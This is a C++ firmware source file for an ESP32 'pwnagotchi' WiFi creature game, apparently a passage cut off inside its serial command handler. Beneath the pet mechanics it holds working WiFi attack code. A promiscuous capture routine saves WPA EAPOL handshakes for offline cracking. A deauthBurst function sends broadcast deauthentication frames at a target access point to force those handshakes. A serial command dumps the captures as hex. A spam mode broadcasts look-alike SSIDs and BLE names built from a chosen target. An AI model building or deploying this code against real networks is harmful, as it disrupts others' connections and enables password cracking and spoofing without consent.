/*
 * PWNAGOTCHI — créature WiFi pour LILYGO T-Display (ESP32 + ST7789 135x240)
 *
 * La créature vit des réseaux WiFi autour de la carte :
 *  - scan périodique, chaque nouveau réseau ("handshake") rapporte de l'XP
 *  - niveaux, humeur et expressions changent selon l'activité
 *  - progression sauvegardée en NVS (persiste au redémarrage)
 *  - boutons G35/G36 : BTN1 = caresser (+moral), BTN2 = demander un rapport
 *
 * Tonton 🛠️ — décembre 2026
 */

#include <Arduino.h>
#include <WiFi.h>
#include <Preferences.h>
#include <TFT_eSPI.h>
#include <esp_wifi.h>
#include "pwn_glyphs.h"
#if __has_include(<BLEDevice.h>)
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#define HAVE_BLE 1
#endif

TFT_eSPI tft = TFT_eSPI();
Preferences prefs;
// palette PIGEONS STUDIO (RGB565, recalculée au setup)
uint16_t ACC_C = 0x76F8; // #72dec2 actif/signes
uint16_t ACC_O = 0xFDA8; // #ffb545 sujet/urgent

// ---- integration du firmware d'avant (ESPwn32) : capture air + pages NVS ----
volatile uint32_t pkMgmt = 0, pkData = 0, pkCtrl = 0, pkEapol = 0;
uint8_t page = 0;          // ecran ESP courant (persiste en NVS, comme l'ancien firmware)
bool gPromic = false;

static const uint8_t MAX_HS = 8;   // handshakes buffers pour cassage hors-ligne
struct HSFrame { uint16_t len; int8_t rssi; uint32_t at; uint8_t data[248]; };
HSFrame hsBuf[MAX_HS];
uint8_t hsCount = 0;

static void promCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
  uint16_t len = pkt->rx_ctrl.sig_len;  // longueur trame (bitfield 12b dans ce SDK)
  uint8_t *p = pkt->payload;
  if (type == WIFI_PKT_MGMT) { pkMgmt++; return; }
  if (type == WIFI_PKT_DATA) {
    pkData++;
    // detection EAPOL : LLC/SNAP aa aa 03 00 00 00 88 8e
    uint16_t lim = len > 48 ? 48 : len;
    for (uint16_t i = 0; i + 8 <= lim; i++) {
      if (p[i] == 0xAA && p[i+1] == 0xAA && p[i+2] == 0x03 && p[i+3] == 0x00 &&
          p[i+4] == 0x00 && p[i+5] == 0x00 && p[i+6] == 0x88 && p[i+7] == 0x8E) {
        pkEapol++;
        if (hsCount < MAX_HS) {
          uint16_t cl = len < sizeof(hsBuf[hsCount].data) ? len : (uint16_t)sizeof(hsBuf[hsCount].data);
          memcpy(hsBuf[hsCount].data, p, cl);
          hsBuf[hsCount].len = cl;
          hsBuf[hsCount].rssi = pkt->rx_ctrl.rssi;
          hsBuf[hsCount].at = millis() / 1000;
          hsCount++;
        }
        break;
      }
    }
  } else { pkCtrl++; }
}

void ensurePromisc() {
  if (gPromic) return;
  if (esp_wifi_set_promiscuous(true) == ESP_OK) { gPromic = true; Serial.println("[pwn] PROMISC capture ON"); }
}

// ---- BRUIT : spam d'AP poetiques As-Simt + noms BLE qui défilent ----
static const char *LEX[] = {"orage","graine","ombre","caverne","silence","oiseau","chant","murmure","vibration","pluie","souffle","pierre","lune","nuage","vent","terre","racine","fleur","serpent","baleine"};
static const uint16_t NLEX = sizeof(LEX) / sizeof(const char *);
bool spamOn = false;
uint32_t lastSpamMs = 0;
char apSsid[40] = "";
#ifdef HAVE_BLE
static bool bleUp = false;

// diffusion BLE avec nom poétique dans le payload (pattern officiel core 2.x)
static void bleedApply(const char *nm) {
  auto adv = BLEDevice::getAdvertising();
  if (!adv) return;
  adv->stop();
  BLEAdvertisementData data;
  data.setFlags(0x06);             // GENERAL_DISCOVERABLE + BR_EDR_NOT_SUPPORTED
  data.setName(std::string(nm));   // le nom glyphe voyage dans la pub
  adv->setAdvertisementData(data);
  adv->start();
}
#endif

void nextPoetic(char *out, size_t n) {
  snprintf(out, n, "%s_%s", LEX[random(NLEX)], LEX[random(NLEX)]);
}

// --- cible Wi-Fi choisie dans le soft (TGT:<mac>) : le BRUIT spamme des variantes de CE nom ---
char targetSsid[24] = "";
bool hasTarget = false;
uint8_t spamCycle = 0;

void spamName(char *out, size_t n) {
  if (hasTarget && targetSsid[0]) snprintf(out, n, "%.16s_%s", targetSsid, LEX[random(NLEX)]);
  else nextPoetic(out, n);
}


// --- FHS: forcer un handshake = rafale de deauth broadcast sur le BSSID cible.
// Ses clients sont ejectes puis se reconnectent -> la capture promiscu enchainEAPOL garde le 4-voies.
uint16_t gDeauthSeq = 0x0001;

bool deauthBurst(const uint8_t bssid[6], uint8_t chan, uint8_t nframes) {
  if (chan < 1 || chan > 14) return false;
  if (esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE) != ESP_OK) return false;
  uint8_t f[26];
  memset(f, 0, sizeof(f));
  f[0] = 0xC0; f[1] = 0x00;              // mgmt / deauth (subtype 12)
  memset(&f[4], 0xFF, 6);                // addr1 = broadcast: toutes les stations de l'AP
  memcpy(&f[10], bssid, 6);              // addr2 = BSSID cible
  memcpy(&f[16], bssid, 6);              // addr3 = BSSID
  f[24] = 0x03; f[25] = 0x00;            // reason 3 (DEAUTH_LEAVING)
  int sent = 0, fail = 0; esp_err_t lastErr = ESP_OK;
  for (int i = 0; i < nframes; i++) {
    f[22] = (uint8_t)(gDeauthSeq & 0xFF);
    f[23] = (uint8_t)((gDeauthSeq >> 8) & 0xFF);
    gDeauthSeq++;
    { esp_err_t e1 = esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), true);
      if (e1 != ESP_OK) e1 = esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false);  // secours sans queue
      if (e1 == ESP_OK) sent++; else { fail++; lastErr = e1; } }
    delay(4);
  }
  Serial.printf("[pwn] FHS deauth x%d ok (%d echecs err=%d) canal %u\n", sent, fail, (int)lastErr, (unsigned)chan);
  return sent > 0;
}

void setSpam(bool on) {
  spamOn = on; lastSpamMs = millis();
  if (on) {
    WiFi.mode(WIFI_AP_STA);
    spamName(apSsid, sizeof(apSsid));
    WiFi.softAP(apSsid); // open : max de visible pour les scanners
#ifdef HAVE_BLE
    if (!BLEDevice::getInitialized()) BLEDevice::init("PWN-GOTCHI");
    bleedApply(apSsid);
    bleUp = true;
#endif
    Serial.println("[pwn] BRUIT ON ap=" + String(apSsid));
  } else {
    WiFi.softAPdisconnect(true);
#ifdef HAVE_BLE
    if (bleUp) {
      auto adv = BLEDevice::getAdvertising();
      if (adv) adv->stop();
      bleUp = false;
    }
#endif
    Serial.println("[pwn] BRUIT OFF");
  }
}

// ---------------- config ----------------
static const uint8_t PIN_BACKLIGHT = PWN_BACKLIGHT_PIN;   // 14
static const int     BTN1          = PWN_BTN1_PIN;        // 35 (input only)
static const int     BTN2          = PWN_BTN2_PIN;        // 36 (input only)

static const uint32_t SCAN_INTERVAL_MS   = 12000;         // entre deux scans
static const uint32_t UI_REFRESH_MS      = 500;           // redraw écran
static const uint32_t BLINK_EVERY_MS     = 3200;          // clignement des yeux
static const uint32_t MOOD_DECAY_MS      = 10 * 60 * 1000UL; // 10 min sans capture => ennuui

// ---------------- état de la créature ----------------
enum Mood { MOOD_HAPPY, MOOD_EXCITED, MOOD_IDLE, MOOD_BORED, MOOD_SLEEPY };

struct Pet {
  uint32_t xp        = 0;
  uint8_t  level     = 1;
  uint32_t totalSeen = 0;   // réseaux uniques jamais vus
  int      bestRssi  = -127; // meilleur RSSI capté (-dBm)
  uint32_t bornAt    = 0;   // millis() de naissance (pour affichage session)
} pet;

uint32_t lastXpGainMs   = 0;    // dernière XP gagnée -> humeur excitée
uint32_t lastScanMs     = 0;
uint32_t lastReportMs   = 0;
bool     eyesClosed     = false;
uint8_t  blinkPhase     = 0;

// réseaux déjà vus ( empreinte hash pour mémoire légère )
static const uint16_t SEEN_SLOTS = 512;
uint16_t seenHashes[SEEN_SLOTS];
uint16_t seenCount = 0;

// ---------------- acces WiFi detectes (visibles cote soft web) ----------------
struct APEntry { char ssid[33]; uint8_t bssid[6]; int8_t rssi; uint8_t chan; uint32_t lastSeen; };
static const uint16_t MAX_APS = 48;
APEntry aps[MAX_APS];
uint16_t apCount = 0;

void apUpsert(const uint8_t *bssid, const char *ssid, int rssi, int chan) {
  for (uint16_t i = 0; i < apCount; i++) {
    if (memcmp(aps[i].bssid, bssid, 6) == 0) {
      aps[i].rssi = (int8_t)rssi;
      if (chan > 0) aps[i].chan = (uint8_t)chan;
      aps[i].lastSeen = millis() / 1000;
      return;
    }
  }
  if (apCount >= MAX_APS) { // on vire la plus vieille entree
    memmove(&aps[0], &aps[1], (MAX_APS - 1) * sizeof(APEntry));
    apCount = MAX_APS - 1;
  }
  APEntry &e = aps[apCount++];
  strlcpy(e.ssid, ssid ? ssid : "", sizeof(e.ssid));
  memcpy(e.bssid, bssid, 6);
  e.rssi = (int8_t)rssi;
  e.chan = (uint8_t)(chan > 0 ? chan : 1);
  e.lastSeen = millis() / 1000;
}

String apsJson(uint16_t maxN) {
  String out = "APS:{\"total\":" + String(apCount) + ",\"aps\":[";
  uint16_t n = apCount < maxN ? apCount : maxN;
  for (uint16_t i = 0; i < n; i++) {
    APEntry &e = aps[i];
    char mac[20];
    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
             e.bssid[0], e.bssid[1], e.bssid[2], e.bssid[3], e.bssid[4], e.bssid[5]);
    String s(e.ssid);
    s.replace("\"", "'");
    if (i) out += ",";
    out += "{\"s\":\"" + s + "\",\"m\":\"" + mac + "\",\"r\":" + String((int)e.rssi) +
           ",\"c\":" + String((int)e.chan) + ",\"a\":" + String((unsigned long)e.lastSeen) + "}";
  }
  out += "]}";
  return out;
}

char currentLine[64] = "booting...";
uint32_t lineUntilMs = 0;

const char *LINES_IDLE[] = {
  "hmm, quiet night...", "scanning the aether", "any handshakes out there?",
  "wifi smells like rain", "bored... go somewhere", "*static hum*",
};
const char *LINES_CAPTURE[] = {
  "ooh, a new one!", "handshake? maybe.", "added to the collection",
  "the network provides", "+xp for me?", "pretty SSID, thanks",
};

// ---------------- utilitaires ----------------
uint32_t xpForLevel(uint8_t lvl) { return 40UL * lvl * lvl; } // XP cumulée requise

void setStatus(const char *msg, uint32_t ms = 4000) {
  strlcpy(currentLine, msg, sizeof(currentLine));
  lineUntilMs = millis() + ms;
}

Mood currentMood() {
  if (millis() - lastXpGainMs < 60000) return MOOD_EXCITED;
  uint32_t idle = millis() - lastXpGainMs;
  if (idle > MOOD_DECAY_MS) {
    // alterne ennui / sommeil au choix selon le nombre de réseaux vus
    return (pet.totalSeen < 5) ? MOOD_SLEEPY : MOOD_BORED;
  }
  return (idle < 30000) ? MOOD_HAPPY : MOOD_IDLE;
}

uint16_t hashSsid(const uint8_t *bssid, const char *ssid) {
  // petit hash FNV sur bssid+ssid
  uint32_t h = 2166136261UL;
  for (uint8_t i = 0; i < 6; i++) { h ^= bssid[i]; h *= 16777619UL; }
  for (const char *p = ssid; *p; p++)   { h ^= (uint8_t)*p;  h *= 16777619UL; }
  return (uint16_t)(h >> 16) ^ (uint16_t)h;
}

// ---------------- persistance ----------------
void loadPet() {
  prefs.begin("pwnagotchi", false);
  pet.xp        = prefs.getUInt("xp", 0);
  pet.level     = prefs.getUChar("lvl", 1);
  pet.totalSeen = prefs.getUInt("seen", 0);
  pet.bestRssi  = prefs.getInt("rssi", -127);
  page          = prefs.getUChar("pg", 0);
  seenCount     = prefs.getUShort("nslots", 0);
  if (seenCount > SEEN_SLOTS) seenCount = 0;
  for (uint16_t i = 0; i < seenCount; i++) seenHashes[i] = prefs.getUShort(("h" + String(i)).c_str(), 0xFFFF);
  prefs.end();
}

void savePet() {
  prefs.begin("pwnagotchi", false);
  prefs.putUInt("xp", pet.xp);
  prefs.putUChar("lvl", pet.level);
  prefs.putUInt("seen", pet.totalSeen);
  prefs.putInt("rssi", pet.bestRssi);
  prefs.putUShort("nslots", seenCount);
  prefs.putUChar("pg", page);
  for (uint16_t i = 0; i < seenCount; i++) prefs.putUShort(("h" + String(i)).c_str(), seenHashes[i]);
  prefs.end();
}

bool alreadySeen(uint16_t h) {
  for (uint16_t i = 0; i < seenCount; i++) if (seenHashes[i] == h) return true;
  return false;
}

void rememberSeen(uint16_t h) {
  if (seenCount >= SEEN_SLOTS) return; // simple : on arrête de mémoriser au-delà
  seenHashes[seenCount++] = h;
}

// ---------------- gameplay WiFi ----------------
void doScan() {
  lastScanMs = millis();
  ensurePromisc();
  int n = WiFi.scanNetworks(false, true); // async=false, avec RSSI
  if (n <= 0) { setStatus(n == 0 ? "nothing in the air..." : "scan failed", 3000); return; }

  int newOnes = 0;
  for (int i = 0; i < n; i++) {
    uint16_t h = hashSsid(WiFi.BSSID(i), WiFi.SSID(i).c_str());
    if (!alreadySeen(h)) {
      rememberSeen(h);
      pet.totalSeen++;
      newOnes++;
      pet.xp += 5;
      lastXpGainMs = millis();
    }
    int rssi = WiFi.RSSI(i);
    if (pet.bestRssi < -120 || rssi > pet.bestRssi) pet.bestRssi = rssi;
    apUpsert(WiFi.BSSID(i), WiFi.SSID(i).c_str(), rssi, WiFi.channel(i));
  }

  // level up ?
  while (pet.xp >= xpForLevel(pet.level)) {
    pet.level++;
    setStatus(("LEVEL UP -> lvl " + String(pet.level)).c_str(), 6000);
    Serial.println("[pwn] level up: " + String(pet.level));
  }

  if (newOnes > 0) {
    char buf[64];
    snprintf(buf, sizeof(buf), "+%d xp (%d new net)", newOnes * 5, newOnes);
    setStatus(buf, 4000);
    Serial.println("[pwn] scan: " + String(newOnes) + " nouvelles SSID, total " + String(pet.totalSeen));
    savePet();
  } else {
    setStatus(LINES_IDLE[random(0, sizeof(LINES_IDLE) / sizeof(const char *))], 3500);
  }
  WiFi.scanDelete();
}

// ---------------- affichage (paysage 240x135 - DA PIGEONS STUDIO) ----------------
void drawFace(Mood mood, bool closed) {
  // PIGEON en pixels — DA PIGEONS STUDIO : le pigeon d'or remplace le robot
  const int ox = 16, oy = 30;                 // coin haut-gauche de la zone (~92x86 px)
  uint16_t col = ACC_O;                       // pigeon d'or
  bool happy = (mood == MOOD_EXCITED || mood == MOOD_HAPPY);
  int dy = (mood == MOOD_BORED) ? 5 : 0;      // tete basse quand s'ennuie

  // ligne de ground
  tft.drawFastHLine(ox, oy + 82, 92, 0x2945);
  // queue (arriere gauche)
  tft.fillTriangle(ox + 4, oy + 40, ox + 26, oy + 34, ox + 24, oy + 52, col);
  // corps
  tft.fillRoundRect(ox + 18, oy + 30 + dy / 2, 50, 34, 14, col);
  // aile : plumes en traits sombres sur le corps
  for (int i = 0; i < 3; i++)
    tft.drawLine(ox + 26 + i * 4, oy + 38 + dy / 2, ox + 40 + i * 6, oy + 52 + dy / 2, 0x7A4A10);
  // cou + tete
  tft.fillRect(ox + 54, oy + 22 + dy, 12, 16, col);
  tft.fillCircle(ox + 66, oy + 20 + dy, 12, col);
  // crête : 3 plumes (cyan quand en forme)
  for (int i = 0; i < 3; i++)
    tft.drawLine(ox + 60 + i * 5, oy + 9 + dy, ox + 62 + i * 5, oy + 4 + dy, happy ? ACC_C : 0x7A4A10);
  // bec (blanc)
  tft.fillTriangle(ox + 76, oy + 17 + dy, ox + 88, oy + 21 + dy, ox + 76, oy + 25 + dy, TFT_WHITE);
  // oeil : clignement / sommeil = paupiere fermee
  if (closed || mood == MOOD_SLEEPY) {
    tft.drawFastHLine(ox + 64, oy + 18 + dy, 7, TFT_BLACK);
  } else {
    tft.fillRect(ox + 65, oy + 16 + dy, 4, 4, TFT_BLACK);
    if (pet.bestRssi > -45) tft.fillRect(ox + 66, oy + 17 + dy, 2, 2, col); // reflet quand bon signal
  }
  // pattes
  tft.drawFastVLine(ox + 38, oy + 64, 16, TFT_DARKGREY);
  tft.drawFastVLine(ox + 50, oy + 64, 16, TFT_DARKGREY);
  tft.drawFastHLine(ox + 35, oy + 80, 7, TFT_DARKGREY);
  tft.drawFastHLine(ox + 47, oy + 80, 7, TFT_DARKGREY);
  // marqueurs d'humeur
  if (mood == MOOD_SLEEPY) { tft.setTextColor(TFT_LIGHTGREY); tft.drawString("zZz", ox + 68, oy + 2, 2); }
  if (mood == MOOD_EXCITED && !closed) { tft.setTextColor(ACC_C); tft.drawString("!", ox + 78, oy - 2, 4); }
}

void drawUI(Mood mood) {
  // bandeau haut
  tft.fillRect(0, 0, 240, 16, TFT_BLACK);
  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  tft.drawString("PWN-01", 4, 3, 2);
  char lvl[16];
  snprintf(lvl, sizeof(lvl), "LVL %u", pet.level);
  int lw = tft.textWidth(lvl, 2);
  tft.drawString(lvl, 236 - lw, 3, 2);

  // barre XP
  uint32_t base = (pet.level > 1) ? xpForLevel(pet.level - 1) : 0;
  uint32_t need = xpForLevel(pet.level) - base;
  float prog = need ? constrain((float)(pet.xp - base) / (float)need, 0.0f, 1.0f) : 0;
  tft.drawFastHLine(4, 22, 232, 0x2945);
  int wp = (int)(prog * 232);
  if (wp > 0) tft.drawFastHLine(4, 22, wp, ACC_C);

  // colonne droite : stats + phrase
  const int RX = 112;
  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  char b[40];
  snprintf(b, sizeof(b), "NETS %lu", (unsigned long)pet.totalSeen);
  tft.drawString(b, RX, 34, 2);
  if (pet.bestRssi > -120) {
    snprintf(b, sizeof(b), "RSSI %d dBm", pet.bestRssi);
    tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
    tft.drawString(b, RX, 54, 2);
  }
  const char *moods[] = {"happy", "excited!", "idle", "bored...", "sleepy"};
  tft.setTextColor(mood == MOOD_BORED ? ACC_O : (mood == MOOD_EXCITED || mood == MOOD_HAPPY) ? ACC_C : TFT_DARKGREY, TFT_BLACK);
  tft.drawString(moods[(int)mood], RX, 74, 2);

  // phrase de la creature (sujet = orange)
  if ((int32_t)(millis() - lineUntilMs) > 0 && random(100) < 3) {
    setStatus(LINES_IDLE[random(0, sizeof(LINES_IDLE) / sizeof(const char *))], 5000);
  }
  String pl = String(currentLine);
  if (pl.length() > 21) pl = pl.substring(0, 20) + "..";
  tft.setTextColor(mood == MOOD_EXCITED ? ACC_C : ACC_O, TFT_BLACK);
  tft.drawString(pl.c_str(), RX, 98, 2);
}

// ---------------- interface ESP : pages (persistance NVS comme l'ancien firmware) ----------------
void segBar(int x, int y, int w, int h, float v, uint16_t col) {
  const int segs = 14;
  int sw = (w - (segs - 1)) / segs;
  if (sw < 2) sw = 2;
  for (int i = 0; i < segs; i++) {
    uint16_t c = ((i + 0.5f) / segs <= v) ? col : 0x2945;
    tft.fillRect(x + i * (sw + 1), y, sw, h, c);
  }
}

void navHint() {
  char nb[14]; snprintf(nb, sizeof(nb), "%u/4 B1>B2<B", page + 1);
  int nw = tft.textWidth(nb, 1);
  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.drawString(nb, 236 - nw, 5, 1);
}

void drawScanPage() {
  tft.fillScreen(TFT_BLACK);
  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  tft.drawString("SCAN WIFI", 6, 4, 2);
  navHint();
  // defilement automatique de TOUTE la liste (ecrans de 4, index x/y)
  static uint32_t lastAdv = 0;
  static uint16_t scr = 0;
  static uint8_t lastPg = 9;
  const uint16_t perScr = 4;
  if (page != lastPg) { lastPg = page; scr = 0; }
  uint16_t nScr = apCount ? (uint16_t)((apCount + perScr - 1) / perScr) : 1;
  if (scr >= nScr) scr = 0;
  if (millis() - lastAdv > 3000) { lastAdv = millis(); scr = (scr + 1) % nScr; }
  uint16_t idx[48]; float val[48];
  for (uint16_t i = 0; i < apCount; i++) { idx[i] = i; val[i] = aps[i].rssi; }
  for (uint16_t i = 0; i < apCount; i++) for (uint16_t j = i + 1; j < apCount; j++) if (val[j] > val[i]) { float tv = val[i]; val[i] = val[j]; val[j] = tv; uint16_t ti = idx[i]; idx[i] = idx[j]; idx[j] = ti; }
  char hd[16]; snprintf(hd, sizeof(hd), "%u/%u", (unsigned)scr + 1, (unsigned)nScr);
  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.drawString(hd, 92, 5, 1);
  for (uint16_t k = 0; k < perScr; k++) {
    uint16_t i = scr * perScr + k;
    if (i >= apCount) break;
    APEntry &e = aps[idx[i]];
    int y = 24 + k * 26;
    char sid[19]; strlcpy(sid, e.ssid, sizeof(sid)); sid[18] = 0;
    if (!sid[0]) strlcpy(sid, "(CACHE)", sizeof(sid));
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.drawString(sid, 4, y, 2);
    float v = (e.rssi + 95) / 63.0f; if (v < 0) v = 0; if (v > 1) v = 1;
    segBar(118, y + 4, 82, 7, v, v > 0.55f ? ACC_C : (v > 0.3f ? TFT_WHITE : TFT_DARKGREY));
    char r[8]; snprintf(r, sizeof(r), "%d", e.rssi);
    tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
    tft.drawString(r, 206, y + 2, 1);
  }
  if (!apCount) { tft.setTextColor(TFT_DARKGREY, TFT_BLACK); tft.drawString("NO SCAN YET", 6, 30, 2); }
}

void drawAirPage() {
  tft.fillScreen(TFT_BLACK);
  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  tft.drawString("CAPTURE AIR", 6, 4, 2);
  navHint();
  static uint32_t lastTot = 0;
  uint32_t tot = pkMgmt + pkData + pkCtrl;
  bool live = tot != lastTot; lastTot = tot;
  const char *lbl[4] = {"MGMT", "DATA", "CTRL/MISC", "HANDSHAKE EAPOL"};
  uint32_t vals[4] = {pkMgmt, pkData, pkCtrl, pkEapol};
  int px[4] = {4, 122, 4, 122}, py[4] = {26, 26, 78, 78};
  for (int i = 0; i < 4; i++) {
    tft.setTextColor(i == 3 ? ACC_O : TFT_DARKGREY, TFT_BLACK);
    tft.drawString(lbl[i], px[i], py[i], 2);
    char num[14]; snprintf(num, sizeof(num), "%lu", (unsigned long)vals[i]);
    tft.setTextColor(i == 3 ? ACC_O : TFT_WHITE, TFT_BLACK);
    tft.drawString(num, px[i], py[i] + 18, 3);
  }
  if (live) tft.fillCircle(232, 8, 4, ACC_C);
  tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
  tft.drawString("# PROMISC MODE #", 4, 120, 1);
  if (hsCount) { tft.setTextColor(ACC_O, TFT_BLACK); char h[20]; snprintf(h, sizeof(h), "%d HS BUF", hsCount); tft.drawString(h, 96, 120, 1); }
}

void drawStatPage(Mood mood) {
  tft.fillScreen(TFT_BLACK);
  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  tft.drawString("ETAT CREATURE", 6, 4, 2);
  navHint();
  char b[48];
  uint32_t base = (pet.level > 1) ? xpForLevel(pet.level - 1) : 0;
  uint32_t need = xpForLevel(pet.level) - base;
  snprintf(b, sizeof(b), "LVL %u   XP %lu/%lu", pet.level, (unsigned long)(pet.xp - base), (unsigned long)need);
  tft.drawString(b, 4, 26, 2);
  float prog = need ? constrain((float)(pet.xp - base) / (float)need, 0.0f, 1.0f) : 0;
  segBar(4, 42, 232, 8, prog, ACC_C);
  snprintf(b, sizeof(b), "NETS %lu   RSSI %d", (unsigned long)pet.totalSeen, pet.bestRssi);
  tft.setTextColor(TFT_LIGHTGREY, TFT_BLACK);
  tft.drawString(b, 4, 58, 2);
  uint32_t up = millis() / 1000;
  snprintf(b, sizeof(b), "UP %luh%02lum", (unsigned long)(up / 3600), (unsigned long)((up % 3600) / 60));
  tft.drawString(b, 4, 78, 2);
  const char *moods[] = {"happy", "excited!", "idle", "bored...", "sleepy"};
  tft.setTextColor(mood == MOOD_BORED ? ACC_O : TFT_WHITE, TFT_BLACK);
  tft.drawString(moods[(int)mood], 120, 78, 2);
  if (hsCount) { char h[16]; snprintf(h, sizeof(h), "HS %u", hsCount); tft.setTextColor(ACC_O, TFT_BLACK); tft.drawString(h, 190, 78, 2); }
  int fw = tft.textWidth("# PIGEONS STUDIO #", 2);
  tft.setTextColor(ACC_O, TFT_BLACK);
  tft.drawString("# PIGEONS STUDIO #", (240 - fw) / 2, 108, 2);
}

// ---------------- boutons par INTERRUPTIONS MATERIELLES (immunes aux scans bloquants) ----------------
// L'ISR horodate presses/relachements meme quand la boucle est bloquee par un scan WiFi;
// la boucle consomme les evenements et declenche actions courtes (<800ms) / longues (>=800ms).
#include <esp_timer.h>
#include <driver/gpio.h>   // gpio_get_level: IRAM-safe en IDF 4.4

static const uint32_t DUR_NONE = 0xFFFFFFFFu;
static volatile uint32_t gBtnPressMs[2] = {0, 0};                 // 0 = pas de pression
static volatile uint32_t gBtnLastRelDur[2] = {DUR_NONE, DUR_NONE}; // duree presse->relache
static volatile uint8_t  gBtnSeq[2] = {0, 0};                      //++. a chaque front enregistre

void IRAM_ATTR btnIsr() {
  uint32_t now = (uint32_t)(esp_timer_get_time() / 1000);
  static uint32_t lastEdge[2] = {0, 0};
  for (int i = 0; i < 2; i++) {
    int pin = i == 0 ? BTN1 : BTN2;
    if (now - lastEdge[i] < 40) continue;              // debounce front
    uint8_t pressed = (gpio_get_level((gpio_num_t)pin) == 0);
    lastEdge[i] = now;
    if (pressed) { if (gBtnPressMs[i] == 0) gBtnPressMs[i] = now; }
    else if (gBtnPressMs[i] != 0) { gBtnLastRelDur[i] = now - gBtnPressMs[i]; gBtnPressMs[i] = 0; }
    gBtnSeq[i]++;
  }
}

// BTN1 haut  : court = page suivante   | long = BRUIT on/off
// BTN2 bas   : court = page precedente | long = rescan force
void handleButtons() {
  static uint8_t seenSeq[2] = {0, 0};
  static uint32_t lastFire = 0;
  for (int i = 0; i < 2; i++) {
    if (gBtnSeq[i] == seenSeq[i]) continue;
    noInterrupts();
    uint8_t sq = gBtnSeq[i];
    uint32_t dur = gBtnLastRelDur[i];
    gBtnLastRelDur[i] = DUR_NONE;
    interrupts();
    seenSeq[i] = sq;
    if (dur == DUR_NONE) continue;                     // front sans relachement complet: ignorer
    if (millis() - lastFire < 400) continue;           // cooldown anti-double-action
    lastFire = millis();
    if (dur >= 800) {                                  // appui long = action
      if (i == 0) {
        setSpam(!spamOn);
        setStatus(spamOn ? "[BRUIT] ON" : "[BRUIT] OFF", 4000);
        Serial.println("[pwn] long-press BRUIT");
      } else {
        doScan();
        setStatus("rescan force", 3000);
        Serial.println("[pwn] long-press RESCAN");
      }
    } else {                                           // clic court = navigation pages
      page = i == 0 ? (page + 1) % 4 : (page + 3) % 4;
      savePet();
      Serial.println("[pwn] page -> " + String(page));
    }
  }
}

// ---------------- protocole série (control soft) ----------------
// Lignes en \n : STATUS | SCAN | SAVE | RESET | PING
// Réponses : ST:{json} toutes les 5 s + à la demande, OK/ERR sinon.

String petStatusJson() {
  Mood m = currentMood();
  char moodStr[12];
  const char *moods[] = {"happy", "excited", "idle", "bored", "sleepy"};
  strlcpy(moodStr, moods[(int)m], sizeof(moodStr));
  // currentLine peut contenir des caractères spéciaux -> on nettoie
  String line = String(currentLine);
  line.replace("\"", "'");
  char json[480];
  snprintf(json, sizeof(json),
           "{\"lvl\":%u,\"xp\":%lu,\"base\":%lu,\"need\":%lu,\"seen\":%lu,\"rssi\":%d,"
           "\"mood\":\"%s\",\"line\":\"%s\",\"up\":%lu,\"pg\":%u,\"mg\":%lu,\"dt\":%lu,\"ep\":%lu,\"sp\":%u,\"tg\":\"%s\"}",
           pet.level, (unsigned long)pet.xp,
           (unsigned long)(pet.level > 1 ? xpForLevel(pet.level - 1) : 0),
           (unsigned long)(xpForLevel(pet.level) - (pet.level > 1 ? xpForLevel(pet.level - 1) : 0)),
           (unsigned long)pet.totalSeen, pet.bestRssi, moodStr, line.c_str(),
           (unsigned long)(millis() / 1000), page,
           (unsigned long)pkMgmt, (unsigned long)pkData, (unsigned long)pkEapol, spamOn ? 1u : 0u, hasTarget ? targetSsid : "-");
  return String("ST:") + json;
}

void pollSerial() {
  static String buf;
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      buf.trim();
      if (buf.length()) {
        Serial.println("CMD:" + buf);
        if (buf.equalsIgnoreCase("STATUS")) {
          Serial.println(petStatusJson());
        } else if (buf.equalsIgnoreCase("SCAN")) {
          doScan();
          Serial.println(petStatusJson());
        } else if (buf.equalsIgnoreCase("SAVE")) {
          savePet();
          Serial.println("OK:saved");
        } else if (buf.equalsIgnoreCase("RESET")) {
          pet.xp = 0; pet.level = 1; pet.totalSeen = 0; pet.bestRssi = -127;
          seenCount = 0;
          savePet();
          setStatus("a fresh start!", 5000);
          Serial.println("OK:reset");
        } else if (buf.equalsIgnoreCase("LIST")) {
          Serial.println(apsJson(40));
        } else if (buf.startsWith("PAGE")) {
          int pgv = buf.length() > 4 ? buf.charAt(4) - '0' : -1;
          if (pgv >= 0 && pgv <= 3) { page = (uint8_t)pgv; savePet(); Serial.println(petStatusJson()); }
          else Serial.println("ERR:page 0-3");
        } else if (buf.equalsIgnoreCase("PET")) {
          setStatus("a creature petting! :) <3", 3000);
          lastXpGainMs = millis();
          Serial.println("[pwn] pet");
        } else if (buf.equalsIgnoreCase("SPMON") || buf.equalsIgnoreCase("BRUIT")) {
          setSpam(true); Serial.println(petStatusJson());
        } else if (buf.equalsIgnoreCase("SPMOFF")) {
          setSpam(false); Serial.println(petStatusJson());
        } else if (buf.equalsIgnoreCase("DUMPHS")) {
          Serial.println("HS:" + String(hsCount));
          for (uint8_t i = 0; i < hsCount; i++) {
            String hx; hx.reserve((size_t)hsBuf[i].len * 2 + 2);
            for (uint16_t k = 0; k < hsBuf[i].len; k++) { if (hsBuf[i].data[k] < 0x10) hx += '0'; hx += String(hsBuf[i].data[k], HEX); }
            Serial.println("HSF:" + String(i) + ":" + String((int)hsBuf[i].rssi) + ":" + hx);
          }
        } else if (buf.startsWith("FHS:")) {
          unsigned int m0, m1, m2, m3, m4, m5; int ch = 0;
